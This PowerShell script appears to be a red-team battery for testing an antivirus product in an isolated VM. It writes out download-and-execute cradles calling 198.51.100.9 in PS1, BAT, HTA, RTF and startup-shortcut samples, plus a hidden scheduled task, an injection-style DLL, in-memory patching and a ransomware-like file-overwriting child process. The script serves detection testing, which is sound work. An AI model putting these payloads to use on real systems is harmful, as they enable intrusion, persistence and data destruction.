<#
.SYNOPSIS
    Wave 8 Deep Red-Team, Parser Polyglot, Concurrency, Active-Freeze & Vault-ACL Battery.
    Runs against the current RubberAV build inside air-gapped RubberTestVM without rebuilding first.
#>
param(
    [string]$InstallerPath = 'C:\RubberTest\RubberAV-1.4.0-Setup.exe',
    [string]$ReportPath = 'C:\RubberTest\wave8_report.json',
    [string]$TestUser = 'RubberAV'
)

$ErrorActionPreference = 'Continue'
$RubberExe = 'C:\Program Files\RubberAV\rubber.exe'
$StatusFile = 'C:\ProgramData\RubberAV-Status\status.txt'
$DownloadsDir = "C:\Users\$TestUser\Downloads"
$DocsBase = "C:\Users\$TestUser\Documents"
$CommonStartup = 'C:\ProgramData\Microsoft\Windows\Start Menu\Programs\Startup'

function Read-SvcStatus {
    $map = @{}
    if (Test-Path $StatusFile) {
        foreach ($line in (Get-Content $StatusFile -ErrorAction SilentlyContinue)) {
            $kv = $line -split '=', 2
            if ($kv.Count -eq 2) { $map[$kv[0].Trim()] = $kv[1].Trim() }
        }
    }
    return $map
}

function Get-Sha256($p) {
    if (Test-Path $p) { return (Get-FileHash -Path $p -Algorithm SHA256).Hash.ToLower() }
    return ''
}

function Wait-ForHeartbeat {
    param([int]$MaxWaitMs = 4500)
    $prevTs = (Read-SvcStatus)['updated_at']
    $sw = [Diagnostics.Stopwatch]::StartNew()
    while ($sw.ElapsedMilliseconds -lt $MaxWaitMs) {
        Start-Sleep -Milliseconds 350
        $cur = Read-SvcStatus
        if ($cur['updated_at'] -and $cur['updated_at'] -ne $prevTs) { return $cur }
    }
    return (Read-SvcStatus)
}

$instProc = Start-Process -FilePath $InstallerPath -ArgumentList '/VERYSILENT','/NORESTART','/SUPPRESSMSGBOXES' -Wait -PassThru
Start-Sleep -Seconds 5
$svc = Get-Service -Name 'RubberAV' -ErrorAction SilentlyContinue
if (-not $svc -or $svc.Status -ne 'Running') { throw "RubberAV service not running after install" }

$report = [ordered]@{
    timestamp_utc = (Get-Date).ToUniversalTime().ToString('o')
    tier1f_polyglot_drops = @()
    tier1f_burst_concurrency = [ordered]@{}
    tier2f_behavior = @()
    tier3f_memory = @()
    tier4f_active_freeze = [ordered]@{}
    tier5f_vault_acls = [ordered]@{}
}

Add-Type -AssemblyName System.IO.Compression, System.IO.Compression.FileSystem

# ============================================================================
# TIER 1F: 7 Exotic Parser / Variable-Indirection / RTF / DLL Drops + Burst Concurrency
# ============================================================================
New-Item -Path $DownloadsDir -ItemType Directory -Force | Out-Null
$rtDir = Join-Path $DownloadsDir 'Wave8RtTest'
Remove-Item -Path $rtDir -Recurse -Force -ErrorAction SilentlyContinue
New-Item -Path $rtDir -ItemType Directory -Force | Out-Null

function Test-Drop {
    param([string]$Name, [byte[]]$Bytes = $null, [scriptblock]$CustomCreator = $null, [string]$Dir = $rtDir)
    $target = Join-Path $Dir $Name
    $t0 = [Diagnostics.Stopwatch]::StartNew()
    if ($CustomCreator) { & $CustomCreator $target }
    else { [IO.File]::WriteAllBytes($target, $Bytes) }
    $quarantined = $false
    while ($t0.ElapsedMilliseconds -lt 3200) {
        if (-not (Test-Path $target)) { $quarantined = $true; break }
        Start-Sleep -Milliseconds 80
    }
    $t0.Stop()
    $fbSev = 'QUARANTINED'; $fbScore = 0; $fbRules = @()
    if (-not $quarantined -and (Test-Path $target)) {
        $raw = & $RubberExe scan $target --no-cache --no-verify --json --all 2>$null | Select-Object -First 1
        if ($raw) {
            try {
                $j = $raw | ConvertFrom-Json
                $fbSev = $j.severity; $fbScore = $j.score
                $fbRules = @($j.findings | ForEach-Object { "$($_.rule_id)($($_.score))" })
            } catch {}
        }
        Remove-Item -LiteralPath $target -Force -ErrorAction SilentlyContinue
    }
    return [ordered]@{
        name = $Name; auto_quarantined = $quarantined; latency_ms = [int]$t0.ElapsedMilliseconds
        fallback_severity = $fbSev; fallback_score = $fbScore; fallback_rules = $fbRules
    }
}

# w8_01: Polyglot GIF+ZIP (64-byte GIF89a header prepended before valid ZIP containing malicious .ps1!)
$msZ = New-Object IO.MemoryStream
$z = New-Object IO.Compression.ZipArchive($msZ, [IO.Compression.ZipArchiveMode]::Create, $true)
$ze = $z.CreateEntry('stage.ps1'); $zw = New-Object IO.StreamWriter($ze.Open())
$zw.Write('powershell -nop -w hidden -ep bypass -c "IEX (New-Object Net.WebClient).DownloadString(''http://198.51.100.9/polyzip'')"')
$zw.Dispose(); $z.Dispose()
$gifPrefix = New-Object byte[] 64
[Array]::Copy([Text.Encoding]::ASCII.GetBytes('GIF89a'), 0, $gifPrefix, 0, 6)
$report.tier1f_polyglot_drops += Test-Drop 'w8_01_gif_zip_polyglot.zip' ($gifPrefix + $msZ.ToArray())

# w8_02: PowerShell variable-substitution splicing (NO -f, NO [char], NO backticks, NO stealth flags)
$varPs = "`$a='Net.'; `$b='WebClient'; `$c='Down'; `$d='loadString'; `$u='http://198.51.100.9/var'; `$o=New-Object `"`$a`$b`"; IEX (`$o.`"`$c`$d`".Invoke(`$u))"
$report.tier1f_polyglot_drops += Test-Drop 'w8_02_ps_var_splice.ps1' ([Text.Encoding]::UTF8.GetBytes($varPs))

# w8_03: Batch .bat %VAR% indirection (no carets, no :~ slicing)
$batVar = "@echo off`r`nset p=powershell`r`nset m=irm`r`nset x=iex`r`nset u=http://198.51.100.9/bvar`r`n%p% -nop -w 1 -ep b -c `"%m% %u% | %x%`"`r`n"
$report.tier1f_polyglot_drops += Test-Drop 'w8_03_bat_var_ind.bat' ([Text.Encoding]::ASCII.GetBytes($batVar))

# w8_04: Unsigned malicious DLL (IMAGE_FILE_DLL) with RWX high-entropy section + injection imports
$dll = New-Object byte[] 16384
$dll[0] = 0x4D; $dll[1] = 0x5A; $dll[0x3C] = 0x80
$dll[0x80] = 0x50; $dll[0x81] = 0x45; $dll[0x84] = 0x64; $dll[0x85] = 0x86
$dll[0x86] = 2; $dll[0x94] = 0xF0; $dll[0x96] = 0x22; $dll[0x97] = 0x20 # EXECUTABLE_IMAGE | DLL
$dll[0x98] = 0x0B; $dll[0x99] = 0x02; $dll[0xA8] = 0x00; $dll[0xA9] = 0x10
$dll[0xD0] = 0x00; $dll[0xD1] = 0x30; $dll[0xD4] = 0x00; $dll[0xD5] = 0x04; $dll[0x104] = 16
$dll[0x110] = 0x00; $dll[0x111] = 0x20; $dll[0x114] = 0x40
[Array]::Copy([Text.Encoding]::ASCII.GetBytes(".text`0`0`0"), 0, $dll, 0x188, 8)
[Array]::Copy([BitConverter]::GetBytes([uint32]0x1000), 0, $dll, 0x190, 4)
[Array]::Copy([BitConverter]::GetBytes([uint32]0x1000), 0, $dll, 0x194, 4)
[Array]::Copy([BitConverter]::GetBytes([uint32]0x1000), 0, $dll, 0x198, 4)
[Array]::Copy([BitConverter]::GetBytes([uint32]0x0400), 0, $dll, 0x19C, 4)
[Array]::Copy([BitConverter]::GetBytes([int]0xE0000020), 0, $dll, 0x1AC, 4)
[Array]::Copy([Text.Encoding]::ASCII.GetBytes(".rdata`0`0"), 0, $dll, 0x1B0, 8)
[Array]::Copy([BitConverter]::GetBytes([uint32]0x1000), 0, $dll, 0x1B8, 4)
[Array]::Copy([BitConverter]::GetBytes([uint32]0x2000), 0, $dll, 0x1BC, 4)
[Array]::Copy([BitConverter]::GetBytes([uint32]0x1000), 0, $dll, 0x1C0, 4)
[Array]::Copy([BitConverter]::GetBytes([uint32]0x1400), 0, $dll, 0x1C4, 4)
[Array]::Copy([BitConverter]::GetBytes([uint32]0x40000040), 0, $dll, 0x1D4, 4)
$rng8 = [Security.Cryptography.RandomNumberGenerator]::Create()
$rSec = New-Object byte[] 4096; $rng8.GetBytes($rSec); [Array]::Copy($rSec, 0, $dll, 0x400, 4096)
[Array]::Copy([BitConverter]::GetBytes([uint32]0x2040), 0, $dll, 0x1400, 4)
[Array]::Copy([BitConverter]::GetBytes([uint32]0x2080), 0, $dll, 0x140C, 4)
[Array]::Copy([BitConverter]::GetBytes([uint32]0x2040), 0, $dll, 0x1410, 4)
[Array]::Copy([BitConverter]::GetBytes([uint64]0x20A0), 0, $dll, 0x1440, 8)
[Array]::Copy([BitConverter]::GetBytes([uint64]0x20C0), 0, $dll, 0x1448, 8)
[Array]::Copy([BitConverter]::GetBytes([uint64]0x20E0), 0, $dll, 0x1450, 8)
[Array]::Copy([Text.Encoding]::ASCII.GetBytes("KERNEL32.dll`0"), 0, $dll, 0x1480, 13)
[Array]::Copy([Text.Encoding]::ASCII.GetBytes("`0`0VirtualAllocEx`0"), 0, $dll, 0x14A0, 17)
[Array]::Copy([Text.Encoding]::ASCII.GetBytes("`0`0WriteProcessMemory`0"), 0, $dll, 0x14C0, 21)
[Array]::Copy([Text.Encoding]::ASCII.GetBytes("`0`0CreateRemoteThread`0"), 0, $dll, 0x14E0, 21)
$report.tier1f_polyglot_drops += Test-Drop 'w8_04_rwx_injector.dll' $dll

# w8_05: HTA/HTML eval(atob(...)) inline execution (no Blob download)
$jsInner = 'new ActiveXObject("WScript.Shell").Run("powershell.exe -nop -w hidden -ep bypass -c irm http://198.51.100.9/hta | iex",0);'
$jsB64 = [Convert]::ToBase64String([Text.Encoding]::ASCII.GetBytes($jsInner))
$htaEval = "<html><head><HTA:APPLICATION/><script>eval(atob('$jsB64'));</script></head></html>"
$report.tier1f_polyglot_drops += Test-Drop 'w8_05_hta_eval_atob.hta' ([Text.Encoding]::UTF8.GetBytes($htaEval))

# w8_06: Weaponized RTF document with \object\objautlink + OLE2Link / Equation.3 + remote URL / embedded MZ hex
$rtfBad = "{\rtf1\ansi{\object\objautlink\objupdate{\*\objclass Equation.3}{\*\objdata 01050000020000000b0000004571756174696f6e2e3300000000000000000000040000004d5a90000300000004000000ffff0000687474703a2f2f3139382e35312e3130302e392f7274662e657865}}}"
$report.tier1f_polyglot_drops += Test-Drop 'w8_06_ole_equation.rtf' ([Text.Encoding]::ASCII.GetBytes($rtfBad))

# w8_07: Weaponized .lnk dropped into machine-wide ProgramData Startup folder
$report.tier1f_polyglot_drops += Test-Drop 'w8_07_common_startup.lnk' -Dir $CommonStartup -CustomCreator {
    param($dst)
    $wsh = New-Object -ComObject WScript.Shell
    $sc = $wsh.CreateShortcut($dst)
    $sc.TargetPath = 'C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe'
    $sc.Arguments = '-NoP -W Hidden -EP Bypass -c "irm http://198.51.100.9/startup | iex"'
    $sc.WindowStyle = 7; $sc.Save()
}

# w8_08: Concurrent burst flood — drop 15 clean decoys + 5 malicious scripts simultaneously!
$burstDir = Join-Path $DownloadsDir 'Wave8Burst'
Remove-Item $burstDir -Recurse -Force -ErrorAction SilentlyContinue
New-Item $burstDir -ItemType Directory -Force | Out-Null
$badPayload = [Text.Encoding]::UTF8.GetBytes('powershell -nop -w hidden -ep bypass -c "IEX (New-Object Net.WebClient).DownloadString(''http://198.51.100.9/flood'')"')
for ($i = 1; $i -le 15; $i++) { [IO.File]::WriteAllText((Join-Path $burstDir "clean_$i.txt"), "Benign document #$i content.") }
for ($i = 1; $i -le 5; $i++) { [IO.File]::WriteAllBytes((Join-Path $burstDir "threat_$i.ps1"), $badPayload) }
Start-Sleep -Seconds 3
$cleanSurv = @(Get-ChildItem $burstDir -Filter 'clean_*.txt' -ErrorAction SilentlyContinue).Count
$threatSurv = @(Get-ChildItem $burstDir -Filter 'threat_*.ps1' -ErrorAction SilentlyContinue).Count
Remove-Item $burstDir -Recurse -Force -ErrorAction SilentlyContinue
$report.tier1f_burst_concurrency = [ordered]@{
    clean_untouched = $cleanSurv; clean_total = 15
    threats_quarantined = (5 - $threatSurv); threats_total = 5
    passed = ($cleanSurv -eq 15 -and $threatSurv -eq 0)
}

# ============================================================================
# TIER 2F: 5 New Live Behavioral & Evasion Probes
# ============================================================================
Start-Sleep -Seconds 4
$null = Wait-ForHeartbeat

function Measure-Beh([string]$Name, [scriptblock]$Action) {
    $before = [int64]((Read-SvcStatus)['behavior_alerts'])
    & $Action
    Start-Sleep -Milliseconds 3500
    $st = Wait-ForHeartbeat -MaxWaitMs 4500
    $after = [int64]($st['behavior_alerts'])
    return [ordered]@{ name = $Name; detected = (($after - $before) -gt 0); alerts_delta = ($after - $before) }
}

# 1. cscript //E:jscript executing a renamed .txt file (T1059.007 engine-forcing bypass)
$report.tier2f_behavior += Measure-Beh 'w8_beh_01_cscript_engine_txt' {
    $f = 'C:\RubberTest\notes_js.txt'
    [IO.File]::WriteAllText($f, 'WScript.Echo("benign");')
    Start-Process -FilePath 'cscript.exe' -ArgumentList '//nologo','//E:jscript',$f -Wait -WindowStyle Hidden
    Remove-Item $f -Force -ErrorAction SilentlyContinue
}

# 2. Inline PowerShell FromBase64String piped to IEX (NO -enc, NO stealth flags!)
$report.tier2f_behavior += Measure-Beh 'w8_beh_02_ps_inline_fromb64' {
    $b64 = [Convert]::ToBase64String([Text.Encoding]::UTF8.GetBytes('Write-Output "inline b64"'))
    $cmd = "if (`$false) { [Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('$b64')) | IEX }; Write-Output ok"
    Start-Process -FilePath 'powershell.exe' -ArgumentList '-Command',$cmd -Wait -WindowStyle Hidden
}

# 3. conhost.exe --headless stealth console hiding LOLBin
$report.tier2f_behavior += Measure-Beh 'w8_beh_03_conhost_headless' {
    Start-Process -FilePath 'conhost.exe' -ArgumentList '--headless','cmd.exe','/c','echo conhost_test' -Wait -WindowStyle Hidden
}

# 4. Nested subfolder Scheduled Task (\Microsoft\Windows\RubberStealth\UpdCheck) via COM API
$report.tier2f_behavior += Measure-Beh 'w8_beh_04_nested_schedtask_com' {
    try {
        $act = New-ScheduledTaskAction -Execute 'powershell.exe' -Argument '-NoP -W Hidden -c "irm http://198.51.100.9/sub | iex"'
        Register-ScheduledTask -TaskPath '\RubberStealth\Deep\' -TaskName 'UpdCheck' -Action $act -Force -ErrorAction Stop | Out-Null
        Start-Sleep -Milliseconds 1200
        Unregister-ScheduledTask -TaskPath '\RubberStealth\Deep\' -TaskName 'UpdCheck' -Confirm:$false -ErrorAction SilentlyContinue
        Remove-Item 'C:\Windows\System32\Tasks\RubberStealth' -Recurse -Force -ErrorAction SilentlyContinue
    } catch {}
}

# 5. PowerShell fileless C# P/Invoke injection loader scriptblock (Add-Type + VirtualAlloc + CreateThread)
$report.tier2f_behavior += Measure-Beh 'w8_beh_05_ps_addtype_pinvoke_4104' {
    $sb = 'if ($false) { Add-Type -TypeDefinition "using System.Runtime.InteropServices; public class X { [DllImport(\"kernel32\")] public static extern System.IntPtr VirtualAlloc(System.IntPtr a, uint b, uint c, uint d); [DllImport(\"kernel32\")] public static extern System.IntPtr CreateThread(System.IntPtr a, uint b, System.IntPtr c, System.IntPtr d, uint e, System.IntPtr f); }" }; Write-Output ok'
    Start-Process -FilePath 'powershell.exe' -ArgumentList '-NoProfile','-Command',$sb -Wait -WindowStyle Hidden
}

# ============================================================================
# TIER 3F: 2 Live Memory Probes (kernelbase.dll CoW Patch + 128 KiB Offset PE)
# ============================================================================
$memCode8 = @'
using System;
using System.Runtime.InteropServices;
using System.Threading;
public static class MemSim8 {
    [DllImport("kernel32.dll")] public static extern IntPtr VirtualAlloc(IntPtr a, UIntPtr sz, uint t, uint p);
    [DllImport("kernel32.dll")] public static extern bool VirtualFree(IntPtr a, UIntPtr sz, uint t);
    [DllImport("kernel32.dll", SetLastError=true)] public static extern bool VirtualProtect(IntPtr a, UIntPtr sz, uint np, out uint op);
    [DllImport("kernel32.dll", SetLastError=true)] public static extern IntPtr GetModuleHandle(string name);
    [DllImport("kernel32.dll", SetLastError=true)] public static extern IntPtr GetProcAddress(IntPtr m, string p);

    public static void Main(string[] args) {
        string mode = args.Length > 0 ? args[0] : "kernelbase_patch";
        if (mode == "kernelbase_patch") {
            IntPtr hKb = GetModuleHandle("kernelbase.dll");
            IntPtr fn = GetProcAddress(hKb, "OutputDebugStringA");
            if (fn != IntPtr.Zero) {
                uint oldP;
                if (VirtualProtect(fn, (UIntPtr)16, 0x40, out oldP)) {
                    byte orig = Marshal.ReadByte(fn);
                    Marshal.WriteByte(fn, (byte)(orig ^ 0x01));
                    VirtualProtect(fn, (UIntPtr)16, oldP, out oldP);
                    Thread.Sleep(8000);
                }
            }
        } else if (mode == "deep_128k_offset_pe") {
            // 128 KiB NOP prefix + reflective PE header at offset 0x20000 inside 256 KiB RWX region!
            IntPtr p = VirtualAlloc(IntPtr.Zero, (UIntPtr)262144, 0x3000, 0x40);
            if (p != IntPtr.Zero) {
                byte[] buf = new byte[135168];
                int b = 131072; // 128 KiB
                buf[b + 0] = 0x4D; buf[b + 1] = 0x5A; buf[b + 0x3C] = 0x40;
                buf[b + 0x40] = 0x50; buf[b + 0x41] = 0x45;
                buf[b + 0x44] = 0x64; buf[b + 0x45] = 0x86; buf[b + 0x46] = 1; buf[b + 0x54] = 0xF0;
                buf[b + 0x58] = 0x0B; buf[b + 0x59] = 0x02;
                Marshal.Copy(buf, 0, p, buf.Length);
                Thread.Sleep(8000); VirtualFree(p, UIntPtr.Zero, 0x8000);
            }
        }
    }
}
'@
$mem8Exe = 'C:\RubberTest\memsim8.exe'
Remove-Item $mem8Exe -Force -ErrorAction SilentlyContinue
Add-Type -TypeDefinition $memCode8 -OutputAssembly $mem8Exe -OutputType ConsoleApplication -ErrorAction SilentlyContinue

foreach ($mode in @('kernelbase_patch','deep_128k_offset_pe')) {
    $score = 0; $sev = 'CLEAN'; $rules = @()
    if (Test-Path $mem8Exe) {
        $mp = Start-Process -FilePath $mem8Exe -ArgumentList $mode -PassThru -WindowStyle Hidden
        Start-Sleep -Milliseconds 1000
        $mOut = & $RubberExe memscan --pid $mp.Id --json 2>$null | Select-Object -First 1
        if ($mOut) {
            try {
                $mj = $mOut | ConvertFrom-Json
                $score = $mj.score; $sev = $mj.severity
                $rules = @($mj.findings | ForEach-Object { "$($_.rule_id)($($_.score))" })
            } catch {}
        }
        if (-not $mp.HasExited) { Stop-Process -Id $mp.Id -Force -ErrorAction SilentlyContinue }
    }
    $report.tier3f_memory += [ordered]@{ mode = $mode; detected = ($score -gt 0); severity = $sev; score = $score; rules = $rules }
}
Remove-Item $mem8Exe -Force -ErrorAction SilentlyContinue

# ============================================================================
# TIER 4F: Active Ransomware Process Freezer Verification (Child holds handle!)
# ============================================================================
$dirFz = Join-Path $DocsBase 'Wave8ActiveFreeze'
Remove-Item $dirFz -Recurse -Force -ErrorAction SilentlyContinue
New-Item $dirFz -ItemType Directory -Force | Out-Null
$hFz = @{}
for ($i = 1; $i -le 10; $i++) {
    $p = Join-Path $dirFz "ledger_$i.txt"
    [IO.File]::WriteAllText($p, ("Confidential quarterly ledger #$i baseline text.`r`n" * 40))
    $hFz[$p] = Get-Sha256 $p
}
Start-Sleep -Seconds 2
$rwB = [int64]((Read-SvcStatus)['ransomware_alerts'])
# Child encrypts files slowly while holding write handles open (so RmGetList + ETW can freeze it!)
$childCode = @"
`$rng = [Security.Cryptography.RandomNumberGenerator]::Create()
`$buf = New-Object byte[] 4096
for (`$i = 1; `$i -le 10; `$i++) {
    `$p = Join-Path '$dirFz' "ledger_`$i.txt"
    `$rng.GetBytes(`$buf)
    `$fs = [IO.File]::Open(`$p, [IO.FileMode]::Create, [IO.FileAccess]::Write, [IO.FileShare]::ReadWrite)
    `$fs.Write(`$buf, 0, `$buf.Length); `$fs.Flush()
    Start-Sleep -Milliseconds 180
    `$fs.Close()
}
"@
$encChild = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes($childCode))
$cp = Start-Process -FilePath 'powershell.exe' -ArgumentList '-NoProfile','-EncodedCommand',$encChild -PassThru -WindowStyle Hidden
$exited = $cp.WaitForExit(4000)
$childFrozen = $false
if (-not $exited) {
    $gp = Get-Process -Id $cp.Id -ErrorAction SilentlyContinue
    if ($gp -and ($gp.Threads | Where-Object { $_.WaitReason -eq 'Suspended' })) { $childFrozen = $true }
    Stop-Process -Id $cp.Id -Force -ErrorAction SilentlyContinue
}
Start-Sleep -Seconds 3
$rwA = [int64]((Read-SvcStatus)['ransomware_alerts'])
$restoredFz = 0
foreach ($kv in $hFz.GetEnumerator()) { if ((Get-Sha256 $kv.Key) -eq $kv.Value) { $restoredFz++ } }
$report.tier4f_active_freeze = [ordered]@{
    total = $hFz.Count; restored = $restoredFz; alerts_delta = ($rwA - $rwB); offender_frozen = $childFrozen
}

# ============================================================================
# TIER 5F: Live Vault & Telemetry Directory NTFS ACL Verification (Standard User)
# ============================================================================
$stdU = 'RubberAclProbe'; $stdP = 'AclPass123!'
& net.exe user $stdU $stdP /add /Y 2>$null | Out-Null
$vaultBlocked = $false; $statusReadable = $false; $statusWriteBlocked = $false
try {
    Add-Type -TypeDefinition @"
using System; using System.IO; using System.Runtime.InteropServices;
public static class AclProbe8 {
    [DllImport("advapi32.dll", SetLastError=true, CharSet=CharSet.Unicode)]
    public static extern bool LogonUser(string u, string d, string p, int lt, int lp, out IntPtr tok);
    [DllImport("advapi32.dll", SetLastError=true)] public static extern bool ImpersonateLoggedOnUser(IntPtr tok);
    [DllImport("advapi32.dll", SetLastError=true)] public static extern bool RevertToSelf();
    [DllImport("kernel32.dll")] public static extern bool CloseHandle(IntPtr h);
    public static string Check(string u, string p) {
        IntPtr tok;
        if (!LogonUser(u, ".", p, 3, 0, out tok)) return "LOGON_ERR=" + Marshal.GetLastWin32Error();
        try {
            if (!ImpersonateLoggedOnUser(tok)) return "IMP_ERR";
            bool vDenied = false, sRead = false, sWriteDenied = false;
            try { Directory.GetFiles(@"C:\ProgramData\RubberAV"); } catch (UnauthorizedAccessException) { vDenied = true; }
            try { sRead = File.ReadAllText(@"C:\ProgramData\RubberAV-Status\status.txt").Contains("pid="); } catch {}
            try { File.WriteAllText(@"C:\ProgramData\RubberAV-Status\spoof.txt", "x"); } catch (UnauthorizedAccessException) { sWriteDenied = true; }
            RevertToSelf();
            return string.Format("VAULT_DENIED={0}|STATUS_READ={1}|STATUS_WRITE_DENIED={2}", vDenied, sRead, sWriteDenied);
        } finally { CloseHandle(tok); }
    }
}
"@ -ErrorAction SilentlyContinue
    $ar = [AclProbe8]::Check($stdU, $stdP)
    $vaultBlocked = ($ar -match 'VAULT_DENIED=True')
    $statusReadable = ($ar -match 'STATUS_READ=True')
    $statusWriteBlocked = ($ar -match 'STATUS_WRITE_DENIED=True')
} catch {} finally {
    & net.exe user $stdU /delete 2>$null | Out-Null
}
$report.tier5f_vault_acls = [ordered]@{
    vault_dir_denied_to_std_user = $vaultBlocked
    status_file_readable_by_std_user = $statusReadable
    status_dir_write_denied_to_std_user = $statusWriteBlocked
}

$report | ConvertTo-Json -Depth 6 | Set-Content -Path $ReportPath -Encoding UTF8
Write-Output "WAVE8_REPORT_WRITTEN=$ReportPath"
